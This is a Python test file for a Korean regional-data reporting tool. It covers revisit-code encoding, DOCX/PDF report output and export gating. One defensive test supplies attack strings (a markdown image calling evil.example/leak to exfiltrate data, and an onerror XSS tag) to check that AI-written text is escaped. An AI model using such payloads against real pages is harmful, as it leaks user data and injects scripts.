"""보고서(render_report)·그림·재방문 코드."""

from datetime import date

import pytest
from docx import Document

from oreum.analysis.effect import Event, estimate_effect, falsify
from oreum.analysis.status import compute_status
from oreum.data import refs
from oreum.data.synthetic import SynthConfig, default_event, make_panel, to_monthly
from oreum.report import figures
from oreum.report.render import ReportInput, render_report, source_label, template_texts
from oreum.report.revisit import ALPHABET, RevisitCodeError, RevisitPlan, decode, encode, format_code
from oreum.rules import default_rules
from oreum.schema.results import LevelPoint

R = default_rules()
AEWOL = refs.emd_code("애월읍")
PNG = b"\x89PNG\r\n\x1a\n"

PLAN = RevisitPlan(
    kind="single", dataset_id="hub:583", metric_id="pop_visit", targets=(refs.emd_code("대정읍"),),
    start=date(2024, 11, 28), length=4, rules_version=1, seed=20261120, rain=True,
)  # fmt: skip
CODE = encode(PLAN)


# ---------------------------------------------------------------- 재방문 코드


def test_재방문_코드는_16자이고_되돌리면_같은_계획():
    """형식 2 (2026-11-05): 손으로 옮겨 적기 쉽게 32자 → 16자 (지역 1~2곳)."""
    assert len(CODE) == 16 and set(CODE) <= set(ALPHABET)
    assert decode(CODE) == PLAN
    assert decode(format_code(CODE).lower()) == PLAN  # 구분자·소문자 허용
    assert format_code(CODE).count("-") == 3


def test_지역이_많거나_시드가_다르면_코드가_조금_길어진다():
    four = tuple(refs.emd_code(n) for n in ("구좌읍", "성산읍", "표선면", "남원읍"))
    multi = RevisitPlan(**{**PLAN.__dict__, "kind": "multi", "targets": four})
    assert len(encode(multi)) == 20 and decode(encode(multi)) == multi
    odd = RevisitPlan(**{**PLAN.__dict__, "seed": 7})
    assert decode(encode(odd)) == odd


def test_예전_32자_코드도_읽는다():
    from oreum.report.revisit import _encode_v1

    old = _encode_v1(PLAN)
    assert len(old) == 32 and decode(old) == PLAN


def test_시차_시행_코드도_되돌아온다():
    targets = tuple(refs.emd_code(n) for n in ("구좌읍", "성산읍", "표선면"))
    plan = RevisitPlan(
        kind="staggered", dataset_id="hub:583", metric_id="pop_visit", targets=targets,
        start=date(2024, 3, 1), length=30, rules_version=1, seed=7, stagger_days=(31, 61),
        direction="up", bundle="B", commercial=True,
    )  # fmt: skip
    assert decode(encode(plan)) == plan


def test_한_글자만_틀려도_알아챈다():
    for i in range(len(CODE)):
        for ch in ALPHABET:
            if ch != CODE[i]:
                with pytest.raises(RevisitCodeError):
                    decode(CODE[:i] + ch + CODE[i + 1 :])


@pytest.mark.parametrize(("text", "msg"), [("ABC", "16자"), ("U" * 16, "쓸 수 없는 글자")])
def test_잘못된_모양의_코드(text, msg):
    with pytest.raises(RevisitCodeError, match=msg):
        decode(text)


def test_코드에_넣을_수_없는_값은_거부():
    with pytest.raises(ValueError, match="비트 범위"):
        encode(RevisitPlan(**{**PLAN.__dict__, "length": 300}))


# ---------------------------------------------------------------- 보고서


@pytest.fixture(scope="module")
def monthly_status():
    m = to_monthly(make_panel(SynthConfig(), 0).panel)
    return compute_status(m, [AEWOL], date(2024, 1, 1), date(2024, 6, 30))


def _inp(status, **kw) -> ReportInput:
    base = dict(
        run_id="r_test", question="애월읍 외식업 매출 2026년 상반기 추이", grade="R",
        dataset_name="외식업 포스 이용 현황(읍면동)", data_start=date(2024, 1, 1), data_end=date(2024, 6, 30),
        revisit_code=CODE, synthetic=True, status=status,
    )  # fmt: skip
    return ReportInput(**{**base, **kw})


def test_묶음_A는_지수_그림과_증감률_표_보고서를_쓴다(monthly_status, tmp_path):
    res = render_report(_inp(monthly_status), R, tmp_path)
    assert res.gate.passed and res.written
    names = sorted(p.relative_to(tmp_path / "r_test").as_posix() for p in res.files)
    assert names == [
        "export_reason.txt",
        "figures/fig_index.png",
        "report.docx",
        "report.pdf",
        "tables/tbl_yoy.png",
    ]
    assert (tmp_path / "r_test/figures/fig_index.png").read_bytes().startswith(PNG)
    text = "\n".join(p.text for p in Document(tmp_path / "r_test/report.docx").paragraphs)
    assert format_code(CODE) in text and "제주빅데이터센터" in text and "가상 데이터" in text
    assert "fig_level" not in (tmp_path / "r_test/export_reason.txt").read_text(encoding="utf-8")


def test_수준_그림을_더하면_막히고_파일을_하나도_쓰지_않는다(monthly_status, tmp_path):
    res = render_report(_inp(monthly_status, add_level_figure=True), R, tmp_path)
    assert not res.gate.passed and not res.written
    assert "G3_GROWTH_WITH_LEVEL" in res.gate.label
    assert not (tmp_path / "r_test").exists()


def test_묶음_B는_수준_그림만_내고_작은_칸을_범주화한다(monthly_status, tmp_path):
    small = monthly_status.model_copy(
        update={"level_series": [LevelPoint(date=p.date, value=p.value, count=5 if i == 0 else 50)
                                 for i, p in enumerate(monthly_status.level_series)]}
    )  # fmt: skip
    res = render_report(_inp(small, bundle="B"), R, tmp_path)
    assert res.gate.passed
    names = {p.name for p in res.files}
    assert "fig_level.png" in names and "fig_index.png" not in names and "tbl_yoy.png" not in names
    assert any("«10 미만»" in f for f in res.gate.auto_fixes)


def test_O등급은_반출_사유_문안이_없다(monthly_status, tmp_path):
    res = render_report(_inp(monthly_status, grade="O", synthetic=False), R, tmp_path)
    assert res.gate.passed and res.gate.label == "O등급: 반출 제한 없음"
    names = {p.name for p in res.files}
    assert "export_reason.txt" not in names and {"fig_index.png", "fig_level.png"} <= names
    assert source_label(_inp(monthly_status, grade="O"), R).startswith("제주데이터허브")


def test_효과_판정_문장에는_판정_단계와_숫자_종류가_붙는다():
    cfg = SynthConfig()
    e = default_event(cfg, size=0.4)
    sp = make_panel(SynthConfig(effects=(e,)), 0)
    ev = Event(e.targets, e.start, e.end)
    res = falsify(sp.panel, estimate_effect(sp.panel, ev, R), R, sp.rain)
    texts = template_texts(_inp(None, effect=res, grade="O"))
    text, nums = texts[0]
    assert text.startswith(("근거 강함", "근거 약함", "근거 없음"))
    assert {n.kind for n in nums} >= {"pct", "rank"}
    assert "p =" not in text  # 통계 용어는 «자세히»에만 (2026-11-05 점검)
    # 화면 타일과 같은 «N번 중 k번꼴» (예전 «견주어 1위»는 지역 순위로 읽혔음, 화면 점검 B10)
    assert f"{res.n_placebo + 1}번 중" in text and "위)" not in text
    assert not any(n.kind in {"level", "count"} for n in nums)


def test_수준_그림은_작은_칸을_그리지_않는다():
    pts = [LevelPoint(date=date(2024, m, 1), value=v, count=c) for m, v, c in [(1, 100, 50), (2, 9.4, None)]]
    png, drawn_min = figures.level_figure(pts, "t", "출처", min_cell=10, small_label="10 미만")
    assert png.startswith(PNG) and drawn_min == 50  # 9.4는 건수가 없어 값 자체로 판단 → 범주화


def test_칸이_많은_수준_그림은_달이_바뀌는_칸에만_눈금():
    """일 단위 270칸에 눈금을 다 달면 날짜가 겹쳐 뭉개짐 (2026-11-04 패키지 시험에서 발견)."""
    from datetime import timedelta

    import matplotlib.pyplot as plt

    from oreum.schema.results import LevelPoint

    pts = [LevelPoint(date=date(2024, 4, 6) + timedelta(days=i), value=80000.0) for i in range(270)]
    seen = {}
    real_close = plt.close

    def keep(fig=None):
        seen["ticks"] = len(fig.axes[0].get_xticks())
        real_close(fig)

    plt.close = keep
    try:
        png, _ = figures.level_figure(pts, "수준", "시험", min_cell=10, small_label="10 미만")
    finally:
        plt.close = real_close
    assert png[:4] == b"\x89PNG" and seen["ticks"] == 9  # 2024-04 ~ 2024-12


def test_보고서_docx는_모든_스타일에_한글_글꼴을_지정한다(tmp_path, monthly_status):
    """동아시아 글꼴이 비면 Word가 한글을 □로 그림 (2026-11-04 깨끗한 Windows에서 발견)."""
    import re
    import zipfile

    from oreum.report.render import DOCX_FONT, _docx

    data = _docx(_inp(monthly_status), ["근거 강함: 한글 문장"], {}, ["한계 한 줄"], "출처")
    path = tmp_path / "x.docx"
    path.write_bytes(data)
    xml = zipfile.ZipFile(path).read("word/styles.xml").decode("utf-8")
    for sid in ("Normal", "Heading1", "Heading2", "ListBullet"):
        style = re.search(rf'w:styleId="{sid}".*?</w:style>', xml, re.S).group(0)
        assert f'w:eastAsia="{DOCX_FONT}"' in style and "eastAsiaTheme" not in style, sid


def test_보고서에_분석_한_줄과_화면과_같은_한계가_들어간다(monthly_status, tmp_path):
    """예전엔 질문 칸에 «(폼 입력)»만 있고 화면의 한계 문구가 빠졌음 (2026-11-05 점검)."""
    from oreum.report import messages as msg
    from oreum.report.render import limits_for

    lim = [*limits_for("hub:583", "single"), "내장 데이터가 2023-12-19부터라 그 뒤 기간으로 분석했습니다"]
    res = render_report(
        _inp(monthly_status, question="(폼 입력)", summary="대정읍 …", limits=lim), R, tmp_path
    )
    doc = Document(tmp_path / "r_test/report.docx")
    text = "\n".join(p.text for p in doc.paragraphs)
    # 분석 한 줄은 «한눈에 보기» 표의 대상 줄에 (2026-11-15: 화면과 같은 순서로)
    glance = {r.cells[0].text: r.cells[1].text for r in doc.tables[0].rows}
    assert "질문: (폼 입력)" not in text and glance[msg.GLANCE_TARGET] == "대정읍 …"
    assert list(glance) == [msg.GLANCE_TARGET, msg.GLANCE_RESULT, msg.GLANCE_CAUTION]  # 현황이라 방법 줄 없음
    assert glance[msg.GLANCE_CAUTION] == msg.GLANCE_NO_CAUTION_DOC  # 문서는 합니다체
    heads = [p.text for p in doc.paragraphs if p.style.name == "Heading 2"]
    want = [
        msg.GLANCE_TITLE,
        msg.SECTION_RESULT,
        msg.SECTION_EVIDENCE,
        msg.SECTION_LIMITS,
        msg.SECTION_TAKE_DOC,
    ]
    assert [h.split(" ", 1)[-1] if h[:2].isdigit() else h for h in heads] == want
    assert [h[:2] for h in heads[1:]] == ["01", "02", "03", "04"]
    assert msg.LIMIT_POP_ESTIMATE in text and "2023-12-19부터라" in text
    assert res.gate.passed
    assert limits_for("center:1-19", "status") == []


def test_보고서에_설명을_쓴_AI와_판정에_AI를_쓰지_않았음을_적는다(monthly_status, tmp_path):
    """NFR-18 사용 AI 명시: AI가 설명을 썼으면 모델 이름, 아니면 «정해진 문장 틀»."""
    from oreum.llm.explain import Explanation
    from oreum.report import messages as msg
    from oreum.report.render import explain_source_text
    from oreum.schema.run import LlmCall

    render_report(_inp(monthly_status), R, tmp_path)
    text = "\n".join(p.text for p in Document(tmp_path / "r_test/report.docx").paragraphs)
    assert msg.EXPLAIN_BY_TEMPLATE in text and msg.JUDGE_NO_AI in text

    call = LlmCall(stage="explain", model="claude-haiku-5-5", prompt_version="explain.v1",
                   input_tokens=10, output_tokens=5)  # fmt: skip
    ex = Explanation(answer="가", detail="", limitations=[], numbers=[], source="llm", llm_calls=[call])
    assert explain_source_text(ex) == msg.EXPLAIN_BY_AI.format(model="Claude Haiku 5.5")
    assert explain_source_text(None) == msg.EXPLAIN_BY_TEMPLATE


@pytest.mark.parametrize(
    "attack",
    [
        "![x](http://evil.example/leak?q=1)",  # 이미지: 화면을 여는 순간 외부 주소로 요청
        "[여기를 누르세요](http://evil.example)",
        "<img src=x onerror=alert(1)>",
        "# 큰 제목으로 화면 덮기",
        "| 표 | 만들기 |\n|---|---|",
        "`코드`와 **굵게**, ~~취소선~~",
        "1. 목록\n- 목록",
    ],
)
def test_AI_문장은_마크다운으로_그려지지_않게_글자_그대로_낸다(attack):
    """설명 카드·되묻기 질문·선택지·Agent 기록에 쓰는 msg.plain (2026-11-06 LLM 출구 막기)."""
    import re

    from oreum.report import messages as msg

    out = msg.plain(attack)
    # 마크다운·HTML로 읽힐 기호는 모두 \ 뒤에 있음 → 글자로만 보임
    assert not re.search(r"(?<!\\)[`*_\[\]()#!|<>~]", out)
    assert re.sub(r"\\(.)", r"\1", out).replace("  \n", "\n") == attack  # 글자는 그대로


def test_AI_문장이_나가는_화면은_모두_plain을_거친다():
    from oreum.config import ROOT

    ask = (ROOT / "app" / "views" / "ask.py").read_text(encoding="utf-8")
    result = (ROOT / "app" / "views" / "result.py").read_text(encoding="utf-8")
    assert "msg.plain(loop.ask.question)" in ask and "msg.plain(opt)" in ask and "msg.plain(line)" in ask
    assert "msg.plain(ex.answer)" in result and "msg.plain(ex.detail)" in result


# ---------------------------------------------------------------- 보고서 PDF (2026-11-16)


def test_보고서는_docx와_같은_내용의_PDF로도_나온다(tmp_path, monthly_status):
    """센터 PC에 Word가 있는지 확인하지 못해, Word 없이 열리는 PDF를 함께 냄."""
    import re

    from oreum.report.pdf import report_pdf
    from oreum.report.render import report_blocks

    res = render_report(_inp(monthly_status), default_rules(), tmp_path)
    assert res.written
    names = sorted(p.name for p in res.files)
    assert "report.docx" in names and "report.pdf" in names
    pdf = (tmp_path / "r_test/report.pdf").read_bytes()
    assert pdf.startswith(b"%PDF-") and len(re.findall(rb"/Type /Page\b", pdf)) >= 1
    pngs = [p for p in res.files if p.suffix == ".png"]
    assert pdf.count(b"/Subtype /Image") == len(pngs) > 0  # 그림이 빠지지 않음
    # 그림은 다시 그리지 않고 원래 화소 그대로 (줄여 넣으면 글자가 뭉개짐)
    assert set(re.findall(rb"/Width (\d+)", pdf)) == {b"960"}
    assert b"/FontFile2" in pdf  # 글꼴을 파일에 심음: 한글 글꼴이 없는 PC에서도 깨지지 않음
    reason = (tmp_path / "r_test/export_reason.txt").read_text(encoding="utf-8")
    assert "report.pdf" in reason and "report.docx" in reason
    # 같은 블록이면 같은 파일 (만든 때 고정)
    blocks = report_blocks(_inp(monthly_status), ["글 한 줄"], {}, ["한계 한 줄"], "출처")
    assert report_pdf(blocks, "f") == report_pdf(blocks, "f")
    kinds = [k for k, _ in blocks]
    assert kinds[0] == "h1" and "h2" in kinds and "bullet" in kinds


def test_PDF는_긴_글을_줄_너비에_맞춰_끊고_쪽을_넘긴다():
    from oreum.report import pdf

    long = "가나다라마바사 " * 60 + "띄어쓰기없이아주길게이어지는말" * 12
    blocks = [("h1", "제목"), *[("p", long)] * 12, ("h2", "한계"), ("bullet", long)]
    pages = pdf._Pages(pdf._font())
    prop = pages._prop(10.5, False)
    lines = pages.wrap(long, prop, pdf.CONTENT_W)
    assert len(lines) > 5 and all(pages._width(s, prop) <= pdf.CONTENT_W for s in lines)
    assert "".join(lines).replace(" ", "") == long.replace(" ", "")  # 끊으면서 글자를 잃지 않음
    figs = pdf.layout(blocks, "바닥글")
    assert len(figs) > 1
    for fig in figs:  # 어느 글자도 위아래 여백 밖으로 나가지 않음
        ys = [t.get_position()[1] * pdf.PAGE_H for t in fig.texts]
        assert min(ys) >= 30 and max(ys) <= pdf.PAGE_H - pdf.MARGIN_TOP + 1
    assert figs[0].texts[-1].get_text() == f"1 / {len(figs)}"


def test_그림은_글꼴_힌팅을_끄고_그린다():
    """맑은 고딕의 작은 글자용 보정이 matplotlib과 맞지 않아 «같»의 ㅏ 세로 획이 떨어져 보였음
    (2026-11-16 «전년 같은 달 대비»). 그림을 만드는 곳이 모두 같은 글자 설정(_style)을 거치는지도 봄."""
    import inspect

    import matplotlib.pyplot as plt

    plt.rcParams["text.hinting"] = "default"
    figures.growth_table([], "전년 같은 달 대비", "출처")
    assert plt.rcParams["text.hinting"] == "none"
    src = inspect.getsource(figures)
    makers = [f for f in src.split("\ndef ")[1:] if "plt.subplots(" in f]
    assert makers and all("_style()" in f for f in makers)  # 새 그림 함수가 설정을 빠뜨리지 않게
